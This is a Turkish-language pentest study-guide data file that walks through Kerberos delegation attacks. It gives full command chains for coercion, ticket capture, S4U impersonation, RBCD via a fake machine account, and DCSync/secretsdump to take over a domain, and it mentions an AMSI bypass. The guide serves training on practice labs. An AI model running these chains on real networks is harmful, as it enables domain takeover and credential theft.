/* Section 5 — Kerberos Delegation (Unconstrained / Constrained / RBCD) */
window.GW.push({
  id: "delegation",
  num: 5,
  navTitle: "Delegation (3 tür)",
  title: "Kerberos Delegation (Unconstrained / Constrained / RBCD)",
  stage: "kerberos",
  intro:
    "<p>Delegasyon, bir servisin <b>kullanıcı adına</b> başka bir servise Kerberos ile kimlik " +
    "doğrulamasına izin verir. Yanlış yapılandırıldığında bu, <strong>Domain Admin'e giden en temiz " +
    "yollardan biridir</strong>. Üç tür vardır ve her biri farklı bir AD attribute'una bakar:</p>" +
    "<ul>" +
    "<li><b>Unconstrained</b> — hesap <code>TRUSTED_FOR_DELEGATION</code> (UAC 0x80000). Bu hosta auth eden " +
    "<u>herkesin TGT'si</u> host belleğinde saklanır. DC'yi coerce edip TGT'sini çal → DCSync.</li>" +
    "<li><b>Constrained</b> — hesapta <code>msDS-AllowedToDelegateTo</code> dolu. Sadece listelenen SPN'lere " +
    "delege eder, ama <b>S4U2self + S4U2proxy</b> ile o servise <u>herhangi bir kullanıcıyı taklit</u> edebilirsin.</li>" +
    "<li><b>RBCD</b> — hedef computer objesinde <code>msDS-AllowedToActOnBehalfOfOtherIdentity</code> dolu. " +
    "Yetki hedefte tutulur → hedefe <b>yazma iznin</b> varsa (GenericWrite/GenericAll, bkz [[acl]]) delegasyonu " +
    "<u>sen kurarsın</u>. OSCP'de en sık istismar edilen tür.</li>" +
    "</ul>" +
    "<p>Karar akışı basit: önce <code>findDelegation.py</code> ile üçünü de listele, sonra hangi attribute " +
    "doluysa aşağıdaki ilgili tekniğe dallan.</p>",
  callouts: [
    { kind: "tip", text: "**Tek komutta keşif:** `findDelegation.py '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP` unconstrained + constrained + RBCD hesaplarını birlikte listeler. Sinyale göre dallan: unconstrained → **coerce**, constrained → **getST -impersonate**, RBCD → hedefe **[[acl]]** yaz." },
    { kind: "warn", text: "**Clock skew her şeyi öldürür:** tüm delegasyon saldırıları Kerberos bileti üretir → DC saatinden >5 dk sapma `KRB_AP_ERR_SKEW` verir. `sudo ntpdate $DC_IP` (veya `sudo rdate -n $DC_IP`). Ayrıca `export KRB5CCNAME=...` dosya adı impacket sürümüne göre değişir — `ls -1 *.ccache` ile teyit et. **MachineAccountQuota** sıkı ortamda 0 olabilir → RBCD için o zaman [[acl]] yoluna veya SPN'li mevcut bir hesaba geç." }
  ],
  tables: [
    {
      title: "Üç Delegasyon Türü — attribute → enum → exploit → gereksinim",
      headers: ["Tür", "AD Attribute / Flag", "Enum", "Exploit", "Gereksinim"],
      rows: [
        ["**Unconstrained**", "`TRUSTED_FOR_DELEGATION` (UAC 0x80000)", "`findDelegation.py` · `--trusted-for-delegation`", "printerbug + Rubeus monitor / krbrelayx", "delege HOST'ta local admin **veya** makine anahtarı + coerce"],
        ["**Constrained**", "`msDS-AllowedToDelegateTo` (+ ops. `TRUSTED_TO_AUTH`)", "`findDelegation.py`", "`getST.py -impersonate` / Rubeus `s4u`", "delege hesabın cred'i/hash'i"],
        ["**RBCD**", "`msDS-AllowedToActOnBehalfOfOtherIdentity` (**hedefte**)", "`findDelegation.py` · `dacledit`/BloodHound", "`rbcd.py` + `getST.py`", "hedef computer'da GenericWrite/GenericAll [[acl]] **veya** MAQ>0"]
      ]
    },
    {
      title: "Sinyal → Teknik (bunu gördün → şuna geç)",
      headers: ["🎯 BloodHound / enum sinyali", "→ Teknik"],
      rows: [
        ["Host `TRUSTED_FOR_DELEGATION` işaretli (DC değil) + coerce edebiliyorum", "**Unconstrained**"],
        ["Hesapta `msDS-AllowedToDelegateTo` dolu (SPN listesi var)", "**Constrained**"],
        ["Hedef computer'a `GenericWrite`/`GenericAll`/`WriteDACL` iznim var (AddAllowedToAct edge)", "**RBCD**"],
        ["`MachineAccountQuota > 0` (yeni makine oluşturabiliyorum)", "**RBCD** (FAKE$ oluştur)"]
      ]
    }
  ],
  techniques: [
    {
      id: "delegation-enum",
      title: "Delegasyon Keşfi (üç türü birlikte listele)",
      term: "findDelegation / PowerView / MAQ",
      when: "Elinde geçerli bir domain kullanıcısı var (assumed breach). DA'ya delegasyon yolu olup olmadığını görmek istiyorsun. Bu, üç tekniğin hepsinden ÖNCE gelir.",
      prereq: "En az bir geçerli domain hesabı (cred veya NT hash). Yönetici olman gerekmez — okuma yeterli.",
      commands: [
        { label: "impacket", code: "# üç delegasyon türünü TEK komutta listele (en hızlı yol)\nfindDelegation.py '$DOMAIN/$USER:$PASS' -dc-ip $DC_IP\n# NT hash ile:\nfindDelegation.py -hashes $HASH '$DOMAIN/$USER' -dc-ip $DC_IP\n# Kerberos bileti ile (parolasız): export KRB5CCNAME=... ; ekle -k -no-pass" },
        { label: "nxc", code: "# unconstrained hesaplar (TRUSTED_FOR_DELEGATION)\nnxc ldap $DC_IP -u $USER -p $PASS --trusted-for-delegation\n# MachineAccountQuota — RBCD için makine oluşturabilir miyim? (varsayılan 10)\nnxc ldap $DC_IP -u $USER -p $PASS -M maq" },
        { label: "PowerView", code: "# Unconstrained (DC'leri ele; onlar zaten unconstrained'dir)\nGet-DomainComputer -Unconstrained | ? { $_.samaccountname -ne 'DC01$' } | select samaccountname\n# Constrained (msDS-AllowedToDelegateTo dolu)\nGet-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto\nGet-DomainComputer -TrustedToAuth | select samaccountname,msds-allowedtodelegateto\n# RBCD kurulu hedefler (msDS-AllowedToActOnBehalfOfOtherIdentity dolu)\nGet-DomainComputer | ? { $_.'msds-allowedtoactonbehalfofotheridentity' } | select samaccountname" },
        { label: "ldapsearch", code: "# ham LDAP: bitwise UAC filtresi 524288 = 0x80000 = TRUSTED_FOR_DELEGATION (unconstrained)\nldapsearch -x -H ldap://$DC_IP -D '$USER@$DOMAIN' -w '$PASS' -b 'DC=corp,DC=local' \\\n  '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName" }
      ],
      output: "Delegasyon hesaplarının listesi. `findDelegation.py` çıktısında `AccountName / DelegationType / DelegationRightsTo` sütunları: `Unconstrained`, `Constrained w/ Protocol Transition`, `Constrained` veya `Resource-Based Constrained` görürsün. MAQ çıktısında `MachineAccountQuota: 10` gibi bir değer RBCD kapısını açar.",
      next: "Attribute doluysa dallan: unconstrained → **Unconstrained Delegation** tekniği; constrained → **Constrained Delegation**; RBCD veya MAQ>0 → **RBCD** tekniği. ACL yolu gerekiyorsa [[acl]].",
      stuck: "`findDelegation.py` boş dönüyorsa hesabın gerçekten geçerli mi diye `nxc ldap $DC_IP -u $USER -p $PASS` ile teyit et. LDAP bağlanmıyorsa 636/3268'i dene ya da `-k -no-pass` (Kerberos) kullan. PowerView yüklenmiyorsa `Import-Module .\\PowerView.ps1` (AMSI bypass gerekebilir).",
      boxes: ["Intelligence", "Resourced", "Rebound"],
      deeper: "impacket findDelegation.py · HackTricks → Kerberos Delegation"
    },
    {
      id: "unconstrained",
      title: "Unconstrained Delegation — DC'yi coerce et, TGT'sini çal",
      term: "coerce + Rubeus monitor / krbrelayx",
      when: "BloodHound/enum bir host'u `TRUSTED_FOR_DELEGATION` (unconstrained) işaretledi ve o host DC değil. O hosta auth eden herkesin TGT'si belleğe düşer → DC$'ı coerce edip TGT'sini yakala.",
      prereq: "Unconstrained HOST üzerinde **local admin** (Rubeus monitor için) VEYA o makine hesabının AES256/NT anahtarı (Linux krbrelayx için). Ayrıca coerce yapabilmek için herhangi bir domain hesabı.",
      commands: [
        { label: "Rubeus", code: "# 1) unconstrained HOST üzerinde yakalayıcıyı başlat (LOCAL ADMIN gerekir)\nRubeus.exe monitor /interval:5 /filteruser:DC01$ /nowrap\n# DC01$ = hedef domain controller MAKİNE hesabı — kendi DC adınla değiştir" },
        { label: "impacket", code: "# 2) DC'yi unconstrained HOST'a auth etmeye ZORLA (spooler = MS-RPRN / printerbug)\nprinterbug.py '$DOMAIN/$USER:$PASS'@$DC_IP <UNCONSTRAINED_HOST>\n# alternatif coerce vektörleri (spooler kapalıysa):\npython3 PetitPotam.py -u $USER -p $PASS -d $DOMAIN <UNCONSTRAINED_HOST> $DC_IP   # MS-EFSR\ncoercer coerce -u $USER -p $PASS -d $DOMAIN -t $DC_HOST -l <UNCONSTRAINED_HOST>  # çoklu RPC" },
        { label: "Rubeus", code: "# 3) Rubeus yakaladığı DC01$ TGT'yi base64 basar → belleğe enjekte et\nRubeus.exe ptt /ticket:doIF...base64-ticket...\n# 4) DC$ yetkisiyle DCSync → krbtgt + administrator hash\nmimikatz # lsadump::dcsync /domain:$DOMAIN /user:krbtgt" },
        { label: "krbrelayx", code: "# TAM LINUX yolu: unconstrained makine hesabının AES256 (veya NT) anahtarı gerekir\npython3 krbrelayx.py -aesKey <aes256-of-unconstrained-machine-acct>\n# başka terminalde coerce ($LHOST = krbrelayx'in dinlediği Kali IP):\npython3 printerbug.py '$DOMAIN/$USER:$PASS'@$DC_IP $LHOST\n# krbrelayx 'DC01$.ccache' kaydeder → DCSync\nexport KRB5CCNAME='DC01$.ccache'\nsecretsdump.py -k -no-pass -just-dc $DC_HOST" }
      ],
      output: "Rubeus monitor `[*] Ticket cache size` sonrası `DC01$` için base64 bir TGT basar (ya da krbrelayx `DC01$.ccache` yazar). Bu bilet DC makine hesabının kimliğidir → DCSync ile `krbtgt` NTLM hash'ini alırsın = tam domain compromise.",
      next: "DC$ TGT elde ettin → [[dumping]] (secretsdump/DCSync ile NTDS). krbtgt hash'i ile golden ticket için [[domainpriv]].",
      stuck: "`KRB_AP_ERR_SKEW` → `sudo ntpdate $DC_IP`. printerbug `RPC_S_SERVER_UNAVAILABLE` verirse Spooler kapalıdır → **PetitPotam** (EFSRPC) veya **coercer** dene. Rubeus için unconstrained host'ta local admin şart; yoksa Linux **krbrelayx** yolunu kullan (makine AES/NT anahtarı gerekir). Coerce hedefi DC ($DC_IP), dinleyen ise unconstrained host — ikisini karıştırma.",
      boxes: ["Intelligence", "Multimaster"],
      deeper: "HackTricks → Unconstrained Delegation · dirkjanm.io → Krbrelayx"
    },
    {
      id: "constrained",
      title: "Constrained Delegation — S4U2self + S4U2proxy ile taklit",
      term: "getST -impersonate / Rubeus s4u",
      when: "Bir hesabın (svc kullanıcısı ya da computer) `msDS-AllowedToDelegateTo` alanı dolu (ör. `cifs/DC01`). O hesabın cred'ine/hash'ine sahipsen, listelenen servise <b>administrator'ı taklit ederek</b> bilet alabilirsin.",
      prereq: "Delege eden hesabın parolası VEYA NT hash'i (ör. Kerberoast'tan). Not: `TRUSTED_TO_AUTH_FOR_DELEGATION` (protocol transition) varsa herhangi bir kullanıcıyı taklit edebilirsin; yoksa yalnızca S4U2proxy için önceden forwardable bir bilet gerekir.",
      commands: [
        { label: "impacket", code: "# svc hesabı cifs/$TARGET'a constrained delegation'a sahip → administrator taklidiyle ST al\n# S4U2self (svc kendine 'administrator' adına bilet) + S4U2proxy (o bileti cifs/$TARGET'a çevir)\ngetST.py -spn cifs/$TARGET -impersonate administrator -dc-ip $DC_IP '$DOMAIN/$USER:$PASS'\n# NT hash ile:\ngetST.py -spn cifs/$TARGET -impersonate administrator -dc-ip $DC_IP -hashes $HASH '$DOMAIN/$USER'" },
        { label: "impacket", code: "# bileti kullan → hedefte SYSTEM shell veya hash dump\nexport KRB5CCNAME=administrator.ccache\npsexec.py -k -no-pass $TARGET\n# veya doğrudan dump:\nsecretsdump.py -k -no-pass $TARGET" },
        { label: "Rubeus", code: "# Windows'tan S4U. Delege edilen SPN cifs DEĞİLSE (ör. HTTP/, time/) /altservice ile servisi çevir\n# (sname şifreli korunmadığı için aynı host'ta cifs/host/ldap'a swap edilebilir)\nRubeus.exe s4u /user:svc$ /rc4:<ntlm-hash> /impersonateuser:administrator \\\n  /msdsspn:cifs/$TARGET /altservice:cifs,host,ldap /ptt" }
      ],
      output: "`getST.py` `administrator.ccache` yazar (impersonated administrator → `cifs/$TARGET`). `psexec.py -k` ile hedefte SYSTEM shell açılır. Hedef DC ise bu domain compromise demektir.",
      next: "$TARGET üzerinde SYSTEM → hedef DC ise [[dumping]] (DCSync/secretsdump). Değilse yerel [[privesc]] veya [[dumping]] (LSASS/SAM) ile pivot.",
      stuck: "`.ccache` dosya adı impacket sürümüne göre `administrator@cifs_TARGET@DOMAIN.ccache` biçiminde uzun olabilir → `ls -1 *.ccache` ile gerçek adı bulup export et. **Protocol transition yoksa** (`TRUSTED_TO_AUTH` set değil) S4U2self bileti forwardable olmayabilir → `getST.py -force-forwardable` veya `-additional-ticket <TGS>` ekle. Delege SPN'i cifs değilse Rubeus `/altservice` (veya impacket `-altservice cifs`) ile swap et. `KRB_AP_ERR_SKEW` → `ntpdate $DC_IP`.",
      boxes: ["Return", "Remote"],
      deeper: "HackTricks → Constrained Delegation · harmj0y → 'S4U2Pwnage'"
    },
    {
      id: "rbcd",
      title: "RBCD — FAKE$ oluştur, hedefe yaz, DC'yi ele geçir (tam zincir)",
      term: "addcomputer + rbcd.py + getST",
      when: "Bir hedef computer objesinde `GenericWrite`/`GenericAll`/`WriteDACL` iznin var (BloodHound `AddAllowedToAct` edge) VEYA `MachineAccountQuota > 0`. Referans senaryo: HTB **Resourced**. Bu, OSCP'de delegasyonun en yaygın istismar edilen türüdür.",
      prereq: "Hedef computer objesi üzerinde yazma yetkisi (GenericWrite/GenericAll/WriteDACL, bkz [[acl]]) VEYA MachineAccountQuota>0 (yeni makine oluşturup onu 'FAKE$' olarak kullanmak için). Zaten SPN'li bir computer/gMSA hesabına sahipsen yeni makineye gerek yok.",
      commands: [
        { label: "impacket", code: "# a) SPN'li sahte makine hesabı oluştur (MachineAccountQuota>0 gerekir, varsayılan 10)\naddcomputer.py -computer-name 'FAKE$' -computer-pass 'Fake123!' -dc-ip $DC_IP $DOMAIN/$USER:$PASS\n# LDAPS engelliyse SAMR (SMB) üzerinden:\naddcomputer.py -computer-name 'FAKE$' -computer-pass 'Fake123!' -method SAMR -dc-ip $DC_IP $DOMAIN/$USER:$PASS" },
        { label: "impacket", code: "# b) hedefin msDS-AllowedToActOnBehalfOfOtherIdentity'sine FAKE$'i yaz (delegasyonu KUR)\nrbcd.py -delegate-from 'FAKE$' -delegate-to '$TARGET$' -action write -dc-ip $DC_IP $DOMAIN/$USER:$PASS\n# yazıldığını doğrula:\nrbcd.py -delegate-to '$TARGET$' -action read -dc-ip $DC_IP $DOMAIN/$USER:$PASS" },
        { label: "PowerShell", code: "# Windows alternatifi (RSAT AD modülü) — PrincipalsAllowedToDelegateToAccount\nSet-ADComputer -Identity $TARGET -PrincipalsAllowedToDelegateToAccount FAKE$\nGet-ADComputer $TARGET -Properties PrincipalsAllowedToDelegateToAccount\n# PowerView (raw SD) alternatifi:\n# Set-DomainRBCD -Identity $TARGET -DelegateFrom 'FAKE$'" },
        { label: "impacket", code: "# c) FAKE$ kimliğiyle administrator'ı taklit et → cifs/DC bileti al (S4U2self+S4U2proxy)\ngetST.py -spn cifs/$DC_HOST -impersonate administrator -dc-ip $DC_IP $DOMAIN/'FAKE$':'Fake123!'" },
        { label: "impacket", code: "# d) bileti yükle → DC'de DCSync / SYSTEM shell\nexport KRB5CCNAME=administrator.ccache\nsecretsdump.py -k -no-pass -just-dc $DC_HOST\n# veya interaktif shell:\npsexec.py -k -no-pass $DC_HOST" }
      ],
      output: "`rbcd.py -action read` çıktısında `FAKE$` delegasyon listesinde görünür. `getST.py` `administrator.ccache` yazar → `secretsdump.py -k` DC üzerinde `krbtgt` dahil tüm hash'leri döker. Tam domain compromise.",
      next: "administrator.ccache → [[dumping]] (secretsdump/DCSync ile NTDS). krbtgt hash'i ile persistence/golden ticket için [[domainpriv]].",
      stuck: "**MAQ=0** ise 'FAKE$' oluşturamazsın (`addcomputer` başarısız) → zaten sahip olduğun SPN'li bir computer/gMSA hesabını `-delegate-from` yap veya saf [[acl]] yoluna geç. `rbcd.py write` `Insufficient access` verirse hedefte yazma yetkin yok — BloodHound'da edge'i teyit et. `getST` `KDC_ERR_BADOPTION` → `-force-forwardable` ekle veya SPN'i düzelt. `.ccache` adı farklıysa `ls -1 *.ccache`. `KRB_AP_ERR_SKEW` → `ntpdate $DC_IP`.",
      boxes: ["Resourced", "Rebound", "Multimaster"],
      deeper: "S1ckB0y1337 → Active-Directory-Exploitation-Cheat-Sheet · HackTricks → RBCD"
    }
  ]
});
